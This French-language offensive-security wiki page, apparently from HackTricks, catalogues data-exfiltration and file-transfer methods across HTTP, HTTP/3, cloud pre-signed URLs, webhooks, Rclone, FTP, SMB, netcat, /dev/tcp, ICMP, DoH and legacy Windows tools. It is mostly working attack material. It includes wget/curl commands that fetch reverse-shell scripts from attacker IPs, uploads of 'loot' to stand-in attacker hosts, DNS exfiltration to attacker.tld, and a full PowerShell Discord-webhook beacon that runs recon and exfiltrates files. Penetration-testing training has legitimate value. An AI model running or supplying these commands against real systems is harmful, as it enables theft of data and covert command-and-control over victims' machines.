# Exfiltration

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Pour un exemple complet de mise en staging de données récupérées dans `C:\Users\Public` et de leur exfiltration avec Rclone afin d’imiter des sauvegardes légitimes, consultez le workflow ci-dessous.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## Domaines fréquemment autorisés pour exfiltrer des informations

Consultez [https://lots-project.com/](https://lots-project.com/) pour trouver des domaines fréquemment autorisés qui peuvent être exploités.

## Copier\&coller Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### Téléverser des fichiers

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer affichant les GET et POST (ainsi que les en-têtes)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Module Python [uploadserver](https://pypi.org/project/uploadserver/) :

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### **Serveur HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Si les contrôles de sortie sont configurés pour inspecter le **TCP/443** classique, mais sont permissifs avec l’**UDP/443**, forcer **HTTP/3** peut faire passer le transfert par **QUIC** plutôt que par TLS sur TCP. Le point de terminaison de l’attaquant doit prendre en charge HTTP/3 nativement (par exemple, un reverse proxy ou un endpoint de téléversement qui annonce déjà `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Un article de recherche de 2025 (QUIC-Exfil) a montré que les en-têtes chiffrés et les changements dynamiques d’adresse de QUIC peuvent rendre la détection de l’exfiltration au niveau du pare-feu plus difficile que sur des canaux TLS ou DNS, et a présenté une méthode utilisant l’adresse préférée du serveur pour déguiser l’exfiltration en migration de connexion côté serveur.<sup>[[9]](#references)</sup>

### Téléversements vers un stockage d’objets pré-signés / délégués

Lorsqu’il est possible de créer ou d’obtenir une **URL signée** à courte durée de validité, la victime n’a besoin que d’un client HTTPS standard. Cela évite d’installer des SDK cloud ou des identifiants à longue durée de validité sur l’hôte.<sup>[[8]](#references)</sup> Cela peut aussi se fondre dans le trafic courant vers les stockages d’objets.

**Linux / macOS (`PUT` pré-signé AWS S3)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (`PUT` pré-signé AWS S3)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes :
- Les URLs pré-signées / tokens SAS définissent généralement le **chemin**, la **méthode HTTP** et l’**expiration**.<sup>[[8]](#references)[[10]](#references)</sup>
- Pour Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` est obligatoire.<sup>[[10]](#references)</sup>
- Ce modèle fonctionne bien avec `curl`, `Invoke-WebRequest` ou tout implant personnalisé capable d’envoyer un `PUT` HTTPS brut.

### goshs

[goshs](https://github.com/patrickhener/goshs) est un remplacement autonome de `python3 -m http.server`.<sup>[[4]](#references)</sup>
Il prend en charge l’upload, le download, WebDAV, SFTP, SMB, TLS, l’authentification, les liens de partage et les fonctionnalités de collaboration OOB (capture de DNS, SMTP et de hash NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## Webhooks (Discord/Slack/Teams) pour C2 et Data Exfiltration

Les webhooks sont des endpoints HTTPS en écriture seule qui acceptent du JSON et des parties de fichiers facultatives. Ils sont généralement autorisés vers des domaines SaaS de confiance et ne nécessitent ni OAuth ni clés API, ce qui les rend utiles pour le beaconing et l’exfiltration avec peu de friction.<sup>[[5]](#references)[[6]](#references)</sup>

Idées clés :
- Endpoint : Discord utilise https://discord.com/api/webhooks/<id>/<token>
- POST en multipart/form-data avec une partie nommée payload_json contenant {"content":"..."} et une ou plusieurs parties de fichier facultatives nommées file.
- Schéma de boucle opérateur : beacon périodique -> recon des répertoires -> exfiltration ciblée de fichiers -> dump de recon -> mise en veille. HTTP 204 NoContent/200 OK confirme la livraison.

PoC PowerShell (Discord) :

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes :
- Des schémas similaires s’appliquent à d’autres plateformes de collaboration (Slack/Teams) utilisant leurs incoming webhooks ; adaptez l’URL et le schéma JSON en conséquence.
- Pour l’analyse DFIR des artefacts du cache de Discord Desktop et la récupération via webhook/API, consultez la page associée ci-dessous.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## Artefacts de registre comme canal de retour

Lorsque du code s’exécute déjà dans un worker de build ou de documentation et peut s’authentifier auprès d’un registre de packages, le registre lui-même peut servir de canal de retour. Dans les exemples de GemStuffer, une charge utile a créé un **nouveau gem** contenant des fichiers de réponse récupérés et a tenté de le publier via `/api/v1/gems` de RubyGems ; une autre a écrit la réponse récupérée dans `README.md`, supprimé son chargeur `.yardopts` et tenté de publier une **nouvelle version du même gem**. Cela diffère d’un hook exécuté lors de l’installation et nécessite un identifiant de publication valide ainsi qu’un accès sortant au registre.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Une deuxième variante utilisait la **configuration des webhooks du registre comme stockage**, et non comme callback sortant. Elle compressait une réponse avec zlib, l’encodait en Base64 compatible avec les URL, supprimait le padding et la divisait en segments d’URL numérotés de 220 caractères maximum. Avec une clé autorisée à gérer les webhooks, `POST /api/v1/web_hooks` accepte `gem_name` et `url` ; `GET /api/v1/web_hooks.json` répertorie les URL enregistrées pour ce compte. Les segments numérotés et un marqueur de fin permettent à un lecteur autorisé de reconstituer les données. L’hôte `example.com` de l’exemple n’était qu’un espace réservé dans la valeur enregistrée, et ne prouvait ni l’existence d’un endpoint C2 fonctionnel ni la réussite de la transmission.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Pour le [chemin d’exécution initial de YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), le canal du registre n’est qu’une possibilité après l’exécution. Il faut observer séparément la réussite d’un `POST` ou la présence ultérieure d’un artefact lisible ; les exemples cités montrent principalement des tentatives de publication et d’enregistrement.<sup>[[12]](#references)[[13]](#references)</sup>

## Rclone (exfiltration cloud/de stockage d’objets)

Les opérateurs modernes **préparent souvent le loot localement**, puis utilisent [Rclone](https://rclone.org/) pour faire passer le transfert pour une tâche normale de sauvegarde ou de synchronisation. Voici un schéma pratique :

1. Un remote standard (`s3`, `webdav`, `drive`, `mega`, ...)
2. Un wrapper `crypt` afin que **le contenu et les noms de fichiers soient chiffrés côté client**
3. Un wrapper `chunker` facultatif si le fournisseur impose des limites de taille d’objet ou si vous souhaitez des unités de téléversement plus petites

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes :
- `crypt` peut chiffrer à la fois le contenu et les noms des fichiers.<sup>[[3]](#references)</sup>
- `chunker` découpe de manière transparente les fichiers volumineux et les reconstitue lors du téléchargement.<sup>[[11]](#references)</sup>
- `rclone.conf` stocke les secrets de `crypt` sous une forme **obscurcie**, qui n’offre pas une protection forte au repos.<sup>[[3]](#references)</sup> Pour les opérations de courte durée, préférez une configuration temporaire dédiée et supprimez-la ensuite. Si vous devez la conserver plus longtemps, privilégiez une gestion chiffrée de la configuration (`RCLONE_CONFIG_PASS` / `--password-command`) plutôt que de laisser un `rclone.conf` en clair sur le disque.<sup>[[11]](#references)</sup>
- Si la cible synchronise déjà **OneDrive**, **Google Drive** ou **Dropbox**, copier le loot dans le répertoire synchronisé permet de profiter d’un client déjà approuvé au lieu de déposer un nouveau binaire de transfert.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### Serveur FTP (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### Serveur FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### Serveur FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### **Windows** client

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali en tant que serveur

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Ou créez un partage SMB **avec Samba** :

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) est une alternative à binaire unique qui partage des fichiers via SMB et capture les hashes NTLM des clients qui se connectent.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

L’attaquant doit avoir SSHd en cours d’exécution.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Si la victime dispose de SSH, l’attaquant peut monter un répertoire de la victime sur sa machine.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### Télécharger un fichier depuis la victime

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### Téléverser un fichier sur la victime

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

Grâce à **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## DNS over HTTPS (DoH)

Si le DNS classique sur UDP/53 est bruyant ou bloqué, mais que les connexions HTTPS sortantes sont largement autorisées, le schéma habituel d’exfiltration par labels DNS peut être encapsulé dans des requêtes **DoH** vers un résolveur public. Gardez chaque label bien en dessous de la limite DNS de 63 octets et utilisez un alphabet compatible avec le DNS, comme Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Sur le serveur DNS faisant autorité pour `exf.attacker.tld`, triez les requêtes selon leur préfixe numérique et reconstituez le flux Base32. Ainsi, le transport passe par HTTPS jusqu’au résolveur, plutôt que par le DNS classique sur UDP/53.<sup>[[2]](#references)</sup>

Pour des outils de tunneling DNS bidirectionnel complets (`iodine`, `dnscat2`, etc.), consultez [la page sur le tunneling](tunneling-and-port-forwarding.md).

## **SMTP**

Si vous pouvez envoyer des données à un serveur SMTP, vous pouvez créer un serveur SMTP pour recevoir les données avec Python :

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) peut rapidement lancer un serveur SMTP pour intercepter les callbacks par e-mail lors de scénarios d’exfiltration OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Les e-mails reçus et les callbacks s’affichent directement dans la sortie du terminal.
Peut être combiné avec le serveur de callback DNS pour une couverture OOB complète :

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Par défaut dans XP et 2003 (dans les autres, il doit être ajouté explicitement lors de l’installation)

Dans Kali, **démarrer le serveur TFTP** :

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Serveur TFTP en Python :**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Dans **la victime**, connectez-vous au serveur Kali :

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Télécharger un fichier avec une commande PHP sur une seule ligne :

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Victime**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Le programme `debug.exe` permet non seulement d’inspecter des binaires, mais aussi de les **reconstruire à partir de leur représentation hexadécimale**. Cela signifie qu’en lui fournissant la représentation hexadécimale d’un binaire, `debug.exe` peut générer le fichier binaire. Cependant, il est important de noter que debug.exe a une **limite : il ne peut assembler que des fichiers d’une taille maximale de 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Puis copiez-collez le texte dans le windows-shell et un fichier nommé nc.exe sera créé.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Transférer des fichiers vers Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` backend](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord comme C2 et les preuves mises en cache laissées derrière](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Exécuter un Webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Suite d'analyse forensique Discord (analyseur de cache)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Téléverser des objets avec des URL présignées - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Exploiter la fonctionnalité d'adresse préférée du serveur de QUIC pour mener des attaques d'exfiltration de données](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (REST API) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Documentation Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – Investigation de RubyGems et RubyDoc](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – Analyse de GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API de RubyGems.org – Méthodes gem et webhook](https://guides.rubygems.org/rubygems-org-api/)

{{#include ../banners/hacktricks-training.md}}
